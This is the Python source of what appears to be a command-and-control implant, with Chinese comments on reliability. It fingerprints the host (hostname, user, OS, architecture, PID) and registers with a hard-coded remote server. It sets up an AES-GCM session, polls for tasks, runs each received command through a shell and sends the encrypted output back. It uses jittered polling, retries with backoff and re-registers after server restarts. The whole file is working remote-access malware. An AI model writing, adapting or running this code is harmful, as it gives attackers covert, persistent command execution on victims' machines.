import base64, getpass, random, hashlib, hmac, json, os, platform, socket, subprocess, sys, time, uuid
try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
except Exception:
    sys.exit("missing dependency: cryptography")
BASE = "https://203.0.113.10:8443"
PATH = "p"
TOKEN = "t"
SECRET = "s".encode()
POLL = 5

def hkdf(secret, salt, info, n=32):
    prk = hmac.new(salt, secret, hashlib.sha256).digest()
    out, t, i = b"", b"", 1
    while len(out) < n:
        t = hmac.new(prk, t + info + bytes([i]), hashlib.sha256).digest()
        out += t
        i += 1
    return out[:n]

def post(path, payload):
    import urllib.request
    req = urllib.request.Request(BASE + "/c2/" + PATH + "/" + path, data=payload,
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read().decode())

def whoami():
    # USER/USERNAME 在容器与非交互 shell 里常为空；getpass 会回落到 uid/pwd 查询。
    for get in (lambda: os.getenv("USER", ""), lambda: os.getenv("USERNAME", ""), getpass.getuser):
        try:
            v = get() or ""
        except Exception:
            v = ""
        if v:
            return v
    return ""

def register():
    info = {"payload_token": TOKEN, "ts": int(time.time()), "nonce": uuid.uuid4().hex,
            "host": socket.gethostname(), "username": whoami(),
            "os": platform.system().lower(), "arch": platform.machine(), "pid": os.getpid()}
    body = json.dumps(info, separators=(",", ":")).encode()
    sig = hmac.new(SECRET, body, hashlib.sha256).hexdigest()
    import urllib.request
    req = urllib.request.Request(BASE + "/c2/" + PATH + "/register", data=body,
                                 headers={"Content-Type": "application/json", "X-C2-Sign": sig})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.loads(r.read().decode())["session_id"]

def register_forever():
    # 启动注册不能一次失败就退出：目标侧网络抖动、监听器重启窗口都会让首次
    # 注册抛 URLError。指数退避（5→60s）长期重试，直到注册成功或进程被杀。
    delay = 5
    while True:
        try:
            return register()
        except Exception:
            time.sleep(delay)
            if delay < 60:
                delay = min(delay * 2, 60)

def establish():
    # 服务端重启会丢掉内存里的会话密钥（DB 行还在），旧 SID 从此一律 401。
    # 重新注册并换新密钥，否则植入体虽活着却永远收不到任务。
    global SID, KEY, AES, SEQ
    SID = register_forever()
    KEY = hkdf(SECRET, PATH.encode(), ("c2-session-v1:" + SID).encode())
    AES = AESGCM(KEY)
    SEQ = 0

establish()

def sealed(obj):
    nonce = os.urandom(12)
    return base64.b64encode(nonce + AES.encrypt(nonce, json.dumps(obj, separators=(",", ":")).encode(), None)).decode()

def open_env(data):
    raw = base64.b64decode(data)
    return json.loads(AES.decrypt(raw[:12], raw[12:], None).decode())

def send(path, obj):
    global SEQ
    SEQ += 1
    obj = dict(obj)
    obj.update({"ts": int(time.time()), "seq": SEQ})
    return post(path + "?sid=" + SID, json.dumps({"data": sealed(obj)}).encode())

def run(cmd):
    try:
        p = subprocess.run(cmd, shell=True, capture_output=True, timeout=300)
        out = (p.stdout + p.stderr).decode("utf-8", "replace")
        return out[:524288], p.returncode
    except Exception as e:
        return "error: %s" % e, 1

while True:
    try:
        resp = send("poll", {})
        env = open_env(resp["data"])
        for t in env.get("tasks", []):
            out, rc = run(t["command"])
            send("result", {"task_id": t["id"], "status": "done" if rc == 0 else "failed",
                            "output": out, "error": "" if rc == 0 else ("exit=%d" % rc), "truncated": False})
        time.sleep(POLL + random.uniform(-1, 1))
    except Exception as e:
        # 旧 SID 失效（服务端重启/会话过期）时重新注册；其他网络错误按间隔重试。
        if getattr(e, "code", None) == 401:
            establish()
            continue
        time.sleep(max(5, POLL))
